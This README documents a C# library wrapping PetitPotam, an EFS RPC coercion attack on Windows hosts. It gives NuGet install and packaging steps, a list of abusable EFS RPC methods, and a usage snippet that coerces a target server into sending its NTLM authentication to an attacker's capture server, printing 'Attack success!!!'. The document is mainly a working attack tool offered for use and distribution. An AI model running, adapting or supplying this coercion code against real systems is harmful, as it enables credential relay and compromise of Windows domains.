# PetitPotam C# (.NET Framework 4.7.2)

C# library for [PetitPotam](https://github.com/topotam/PetitPotam) (EFS RPC coercion). Use from your application to trigger NTLM authentication from a target to a capture server. No native stub DLL is required; EFS RPC is implemented in C# via `NdrClientCall2` (rpcrt4.dll) and embedded NDR format strings.

## Install

**NuGet**

```bash
dotnet add package PetitPotam
```

Or add a project reference:

```xml
<ProjectReference Include="path\to\PetitPotam.CSharp\PetitPotam.CSharp.csproj" />
```

## Usage

Reference the library and call the public API:

```csharp
using PetitPotam.CSharp;

var result = PetitPotamClient.Run(
    captureServerIp: "192.168.1.100",  // server that will capture the auth
    targetServerIp: "192.168.1.50",     // target to coerce
    api: EfsApi.EfsRpcOpenFileRaw       // or EfsRpcEncryptFileSrv, etc.
);

if (result.Success)
    Console.WriteLine("Attack success!!!");
else
    Console.WriteLine("Failed: {0} - {1}", result.ErrorCode, result.Message);
```

**Available EFS APIs** (enum `EfsApi`):

| Value | Description |
|-------|-------------|
| `EfsRpcOpenFileRaw` | EfsRpcOpenFileRaw (fixed with CVE-2021-36942) |
| `EfsRpcEncryptFileSrv` | EfsRpcEncryptFileSrv |
| `EfsRpcDecryptFileSrv` | EfsRpcDecryptFileSrv |
| `EfsRpcQueryUsersOnFile` | EfsRpcQueryUsersOnFile |
| `EfsRpcQueryRecoveryAgents` | EfsRpcQueryRecoveryAgents |
| `EfsRpcRemoveUsersFromFile` | EfsRpcRemoveUsersFromFile |
| `EfsRpcAddUsersToFile` | EfsRpcAddUsersToFile |

Your application must run as **x86** (32-bit) when targeting .NET Framework, to match the library.

## Build the package

From the project directory:

```bash
dotnet pack -c Release
```

The `.nupkg` is produced in `bin\Release\`. Publish to NuGet.org or a local feed as needed.

## Build (library only)

- **Visual Studio**: Open `PetitPotam.sln` (in the parent folder). Build the **PetitPotam.CSharp** project.
- **Command line**: `dotnet build PetitPotam.CSharp.csproj` or `msbuild PetitPotam.CSharp.csproj /p:Configuration=Release`.

## Regenerating format strings (optional)

The EFS NDR type and proc format strings are embedded as `EfsTypeFormat.bin` and `EfsProcFormat.bin`. To regenerate them (e.g. after changing the MIDL stub source): build the **PetitPotam.EfsStub** project (Win32), then run `Tools\bin\Debug\ExtractEfsFormatStrings.exe` with arguments `<outputDir>` (e.g. the PetitPotam.CSharp folder) and `<dllDir>` (e.g. `PetitPotam.CSharp\bin\Debug` where the stub DLL was built).

## Requirements

- .NET Framework 4.7.2
- Windows (uses Windows RPC and EFS RPC)
